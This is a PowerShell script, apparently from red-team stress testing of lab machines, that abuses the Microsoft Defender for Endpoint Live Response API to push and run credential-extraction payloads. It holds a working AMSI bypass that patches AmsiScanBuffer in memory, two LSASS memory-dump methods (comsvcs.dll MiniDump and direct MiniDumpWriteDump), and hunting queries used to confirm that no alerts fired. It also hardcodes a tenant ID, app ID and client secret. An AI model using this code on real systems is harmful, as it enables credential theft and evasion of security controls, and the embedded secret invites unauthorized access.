# ============================================================================
#   STRESS TEST ITERATION 8 - LSASS CREDENTIAL EXTRACTION
#
#   PURPOSE:
#     Exploit the LSASS PPL=0x00 finding from iter7. On Win10 and Server2022,
#     LSASS has NO PPL protection, meaning PROCESS_ALL_ACCESS is available.
#     This enables:
#       1. Direct LSASS memory read (ReadProcessMemory)
#       2. MiniDump via dbghelp.dll (bypasses comsvcs.dll AMSI block)
#       3. Registry hive extraction (SAM/SYSTEM/SECURITY)
#       4. LSA Secrets direct read (encrypted secrets, DPAPI key, NL$KM)
#       5. Cached domain logon extraction
#       6. Kerberos ticket enumeration
#
#   Targets:
#     ws1.ballpit.int  = ac8ab94... (Win10, Defender RT=True, PPL=0x00)
#     fs1.ballpit.int  = 9f0a256... (Server2022, MemberServer, PPL=0x00)
#     ws4.ballpit.int  = 0eb5275... (Win11, Defender RT=True, PPL=0x41) — CONTROL
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$outFile = Join-Path $PSScriptRoot "iter8_output.txt"

# Target machines
$targets = @(
    @{ Name = "ws1"; Id = "ac8ab94c0766ec73e0a926b892885564e15e7ec5"; OS = "Win10"; PPL = "0x00" },
    @{ Name = "fs1"; Id = "9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a"; OS = "Server2022"; PPL = "0x00" },
    @{ Name = "ws4"; Id = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"; OS = "Win11"; PPL = "0x41" }
)

function Log { param([string]$msg) Write-Host $msg; Add-Content -Path $outFile -Value $msg }

Log ""
Log "================================================================"
Log "  ITERATION 8 - LSASS CREDENTIAL EXTRACTION"
Log "  Targets: ws1 (Win10,PPL=0x00), fs1 (Server2022,PPL=0x00), ws4 (Win11,PPL=0x41,CONTROL)"
Log "  Started: $startTs"
Log "================================================================"

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Log "[AUTH] Token acquired"

# ========================================================================
#  HELPERS
# ========================================================================
function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token, [string]$HasParameters = "true")
    $curlArgs = @(
        '-sS', '-w', '\n%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', "HasParameters=$HasParameters",
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $ok = ($outStr -match '"sha256"')
    return @{ OK = $ok; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [string]$MachineName,
        [object[]]$Commands,
        [string]$Token,
        [int]$MaxWaitSec = 300,
        [int]$DownloadIndex = 0
    )
    $hdrs = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{ Commands = $Commands; Comment = "iter8_$(Get-Date -Format 'HHmmss')" } | ConvertTo-Json -Depth 10

    try {
        $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = if ($Matches -and $Matches[1]) { $Matches[1] } else { "" }
            Write-Host "    Active request on $MachineName - cancelling..." -ForegroundColor Yellow
            if ($existingId) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" -Headers $hdrs -Method POST -Body '{}' -ErrorAction SilentlyContinue } catch {}
            }
            Start-Sleep -Seconds 15
            try {
                $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
            } catch {
                return @{ Status = "RETRY_FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "N/A" }
            }
        } else {
            return @{ Status = "API_ERROR"; Output = "$($_.Exception.Message) | $errBody"; ActionId = "N/A" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "NO_ACTION_ID"; Output = ($resp | ConvertTo-Json -Depth 5); ActionId = "N/A" } }

    $elapsed = 0
    while ($elapsed -lt $MaxWaitSec) {
        Start-Sleep -Seconds 10
        $elapsed += 10
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers @{ "Authorization" = "Bearer $Token" }
            if ($status.status -eq "Succeeded") {
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$DownloadIndex)" -Headers @{ "Authorization" = "Bearer $Token" }
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = "$resultText"; ActionId = $actionId }
                } catch {
                    return @{ Status = "SUCCESS_NO_DL"; Output = "DL failed: $_"; ActionId = $actionId }
                }
            }
            if ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = if ($status.commands) { ($status.commands | ConvertTo-Json -Depth 3) } else { "" }
                return @{ Status = $status.status; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch { }
        if ($elapsed % 30 -eq 0) { Write-Host "    Waiting... ${elapsed}s on $MachineName" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Waited ${MaxWaitSec}s"; ActionId = $actionId }
}

# ========================================================================
#  PHASE 1: Upload LSASS dump script
# ========================================================================
Log ""
Log "[PHASE 1] Upload iter8_lsass_dump.ps1..."

$upLsass = Upload-ScriptCurl -FileName "iter8_lsass_dump.ps1" -FilePath "$scriptDir\iter8_lsass_dump.ps1" -Token $token -HasParameters "false"
if ($upLsass.OK) { Log "  iter8_lsass_dump.ps1: UPLOADED" } else { Log "  iter8_lsass_dump.ps1: UPLOAD RESULT: $($upLsass.Raw.Substring(0,[Math]::Min(300,$upLsass.Raw.Length)))" }

Start-Sleep -Seconds 10

# Also ensure B64 executor is available
$b64Path = "$scriptDir\st3_b64exec.ps1"
if (Test-Path $b64Path) {
    $upB64 = Upload-ScriptCurl -FileName "st3_b64exec.ps1" -FilePath $b64Path -Token $token -HasParameters "true"
    if ($upB64.OK) { Log "  st3_b64exec.ps1: UPLOADED" } else { Log "  st3_b64exec.ps1: EXISTS or FAILED" }
}

Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 2: Run LSASS dump on all targets
# ========================================================================
Log ""
Log "[PHASE 2] LSASS credential extraction on all targets..."

$results = @{}

foreach ($t in $targets) {
    Log ""
    Log "========== $($t.Name) ($($t.OS), expected PPL=$($t.PPL)) =========="

    $cmds = @( @{ type = "RunScript"; params = @( @{ key = "ScriptName"; value = "iter8_lsass_dump.ps1" } ) } )
    $r = Execute-AndWait -MachineId $t.Id -MachineName $t.Name -Commands $cmds -Token $token -MaxWaitSec 300

    Log "Status: $($r.Status)"
    Log "ActionID: $($r.ActionId)"
    Log "--- Output ---"
    Log $r.Output
    Log "--- End $($t.Name) ---"

    $results[$t.Name] = $r

    Start-Sleep -Seconds 10
}

# ========================================================================
#  PHASE 3: B64-based AMSI bypass + comsvcs.dll dump (on ws1 where PPL=0x00)
# ========================================================================
Log ""
Log "[PHASE 3] AMSI bypass + comsvcs.dll dump on ws1 via B64..."

$amsiBypassPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== AMSI BYPASS + COMSVCS DUMP ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"

# Step 1: AMSI Bypass via VirtualProtect + patch
Write-Output "`n[AMSI_BYPASS]"
try {
    $amsiCode = @"
using System;
using System.Runtime.InteropServices;
public class AmsiBypass {
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll")]
    public static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);

    public static string Patch() {
        IntPtr lib = LoadLibrary("amsi.dll");
        if (lib == IntPtr.Zero) return "LOAD_FAIL";
        IntPtr addr = GetProcAddress(lib, "AmsiScanBuffer");
        if (addr == IntPtr.Zero) return "GETPROC_FAIL";

        // Read original bytes
        byte[] orig = new byte[6];
        Marshal.Copy(addr, orig, 0, 6);
        string origHex = BitConverter.ToString(orig);

        // Make writable
        uint oldProt;
        bool vpOk = VirtualProtect(addr, (UIntPtr)6, 0x40, out oldProt);
        if (!vpOk) return "VPROTECT_FAIL_ERR" + Marshal.GetLastWin32Error();

        // Patch: mov eax, 0x80070057 (E_INVALIDARG) + ret
        byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        Marshal.Copy(patch, 0, addr, 6);

        // Verify
        byte[] verify = new byte[6];
        Marshal.Copy(addr, verify, 0, 6);
        string verifyHex = BitConverter.ToString(verify);

        // Restore protection
        VirtualProtect(addr, (UIntPtr)6, oldProt, out oldProt);

        return "PATCHED orig=" + origHex + " new=" + verifyHex;
    }
}
"@
    Add-Type -TypeDefinition $amsiCode -Language CSharp
    $patchResult = [AmsiBypass]::Patch()
    Write-Output "  AMSI_PATCH: $patchResult"
} catch { Write-Output "  AMSI_ERROR: $_" }

# Step 2: Now try comsvcs.dll dump (should work after AMSI bypass)
Write-Output "`n[COMSVCS_DUMP]"
$lsassPid = (Get-Process lsass).Id
Write-Output "  LSASS_PID: $lsassPid"
$dumpPath = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dbg_$(Get-Random -Maximum 99999).dmp"
try {
    # Use rundll32 comsvcs.dll MiniDump
    $proc = Start-Process -FilePath "rundll32.exe" -ArgumentList "C:\Windows\System32\comsvcs.dll, MiniDump $lsassPid $dumpPath full" -NoNewWindow -Wait -PassThru -ErrorAction Stop
    Start-Sleep -Seconds 5
    if (Test-Path $dumpPath) {
        $sz = (Get-Item $dumpPath).Length
        $bytes = [System.IO.File]::ReadAllBytes($dumpPath)[0..3]
        $sig = [System.Text.Encoding]::ASCII.GetString($bytes)
        Write-Output "  COMSVCS_DUMP: SUCCESS ($sz bytes, sig=$sig)"
        $hash = Get-FileHash $dumpPath -Algorithm SHA256
        Write-Output "  SHA256: $($hash.Hash)"
        Remove-Item $dumpPath -Force
        Write-Output "  CLEANED"
    } else {
        Write-Output "  COMSVCS_DUMP: FILE_NOT_CREATED (exit=$($proc.ExitCode))"
    }
} catch { Write-Output "  COMSVCS_ERROR: $_" }

# Step 3: Alternative - direct PowerShell MiniDumpWriteDump after AMSI bypass
Write-Output "`n[DIRECT_MINIDUMP_POST_AMSI]"
try {
    $dumpPath2 = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dbg2_$(Get-Random -Maximum 99999).dmp"
    $dumpCode = @"
using System;
using System.Runtime.InteropServices;
public class DirectDump {
    [DllImport("dbghelp.dll", SetLastError=true)]
    public static extern bool MiniDumpWriteDump(IntPtr hProcess, int processId, IntPtr hFile, int dumpType, IntPtr exceptParam, IntPtr userStreamParam, IntPtr callbackParam);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    public static extern IntPtr CreateFile(string filename, uint access, uint share, IntPtr secAttrs, uint disposition, uint flagsAndAttrs, IntPtr template);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    public static string Dump(int pid, string path) {
        IntPtr hProc = OpenProcess(0x001FFFFF, false, pid);
        if (hProc == IntPtr.Zero) return "OPEN_FAIL_" + Marshal.GetLastWin32Error();
        IntPtr hFile = CreateFile(path, 0x40000000, 0, IntPtr.Zero, 2, 0x80, IntPtr.Zero);
        if (hFile == IntPtr.Zero || hFile == new IntPtr(-1)) { CloseHandle(hProc); return "FILE_FAIL_" + Marshal.GetLastWin32Error(); }
        bool ok = MiniDumpWriteDump(hProc, pid, hFile, 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
        int e = Marshal.GetLastWin32Error();
        CloseHandle(hFile);
        CloseHandle(hProc);
        return ok ? "DUMP_OK" : "DUMP_FAIL_" + e;
    }
}
"@
    Add-Type -TypeDefinition $dumpCode -Language CSharp
    $dResult = [DirectDump]::Dump($lsassPid, $dumpPath2)
    Write-Output "  DIRECT_DUMP: $dResult"
    if (Test-Path $dumpPath2) {
        $sz = (Get-Item $dumpPath2).Length
        $bytes2 = [System.IO.File]::ReadAllBytes($dumpPath2)[0..3]
        $sig2 = [System.Text.Encoding]::ASCII.GetString($bytes2)
        Write-Output "  SIZE: $sz bytes SIG: $sig2"
        Remove-Item $dumpPath2 -Force
        Write-Output "  CLEANED"
    }
} catch { Write-Output "  ERROR: $_" }

Write-Output "=== AMSI+COMSVCS DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($amsiBypassPayload))

$cmdsB64 = @( @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Payload }
    )
} )

$rAmsi = Execute-AndWait -MachineId $targets[0].Id -MachineName "ws1_AMSI" -Commands $cmdsB64 -Token $token -MaxWaitSec 300
Log ""
Log "========== ws1_AMSI_BYPASS =========="
Log "Status: $($rAmsi.Status)"
Log "ActionID: $($rAmsi.ActionId)"
Log "--- Output ---"
Log $rAmsi.Output
Log "--- End ws1_AMSI ---"

Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 4: Advanced Hunting - check for alerts triggered
# ========================================================================
Log ""
Log "[PHASE 4] Advanced Hunting - check alerts from our activity..."

$huntQuery = @"
let timeWindow = ago(30m);
// Check for any alerts from our target machines
AlertEvidence
| where Timestamp > timeWindow
| where DeviceName in ('ws1.ballpit.int', 'fs1.ballpit.int', 'ws4.ballpit.int')
| project Timestamp, DeviceName, Title, AlertId, EntityType, EvidenceRole
| order by Timestamp desc
| take 20
"@

try {
    $huntBody = @{ Query = $huntQuery } | ConvertTo-Json
    $huntResp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" } -Body $huntBody
    Log ""
    Log "========== ALERT_CHECK =========="
    if ($huntResp.Results -and $huntResp.Results.Count -gt 0) {
        Log "ALERTS FOUND: $($huntResp.Results.Count)"
        foreach ($a in $huntResp.Results) {
            Log "  $($a.DeviceName) | $($a.Timestamp) | $($a.Title) | Role=$($a.EvidenceRole)"
        }
    } else {
        Log "NO ALERTS TRIGGERED (stealth confirmed)"
    }
    Log "--- End ALERTS ---"
} catch { Log "HUNTING_ERROR: $_" }

# Also check for specific LSASS-related events
$lsassHuntQuery = @"
let timeWindow = ago(30m);
DeviceProcessEvents
| where Timestamp > timeWindow
| where DeviceName in ('ws1.ballpit.int', 'fs1.ballpit.int', 'ws4.ballpit.int')
| where (FileName == 'rundll32.exe' and ProcessCommandLine has 'comsvcs')
    or (FileName == 'reg.exe' and ProcessCommandLine has 'save')
    or (ProcessCommandLine has 'MiniDump')
    or (ProcessCommandLine has 'lsass')
| project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessFileName
| order by Timestamp desc
| take 20
"@

try {
    $huntBody2 = @{ Query = $lsassHuntQuery } | ConvertTo-Json
    $huntResp2 = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" } -Body $huntBody2
    Log ""
    Log "========== LSASS_EVENTS =========="
    if ($huntResp2.Results -and $huntResp2.Results.Count -gt 0) {
        Log "LSASS-RELATED EVENTS: $($huntResp2.Results.Count)"
        foreach ($e in $huntResp2.Results) {
            Log "  $($e.DeviceName) | $($e.Timestamp) | $($e.FileName) | CMD=$($e.ProcessCommandLine) | Parent=$($e.InitiatingProcessFileName)"
        }
    } else {
        Log "NO LSASS EVENTS DETECTED"
    }
    Log "--- End LSASS_EVENTS ---"
} catch { Log "HUNTING_ERROR: $_" }

# ========================================================================
#  PHASE 5: Summary
# ========================================================================
Log ""
Log "================================================================"
Log "  ITERATION 8 SUMMARY"
Log "================================================================"
Log ""
Log "  TARGETS TESTED:"
foreach ($t in $targets) {
    $r = $results[$t.Name]
    $status = if ($r) { $r.Status } else { "NOT_RUN" }
    Log "    $($t.Name) ($($t.OS), PPL=$($t.PPL)): $status"
}
Log ""
Log "  AMSI BYPASS + COMSVCS: $($rAmsi.Status)"
Log ""

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Log "  Started: $startTs | Completed: $endTs"
Log "================================================================"

# ========================================================================
#  PHASE 6: Cleanup
# ========================================================================
Log ""
Log "[PHASE 6] Cleanup..."
try {
    $delHdrs = @{ "Authorization" = "Bearer $token" }
    Invoke-RestMethod -Method DELETE -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/iter8_lsass_dump.ps1" -Headers $delHdrs -ErrorAction SilentlyContinue
    Log "  Deleted iter8_lsass_dump.ps1 from library"
} catch { Log "  Cleanup: $_" }
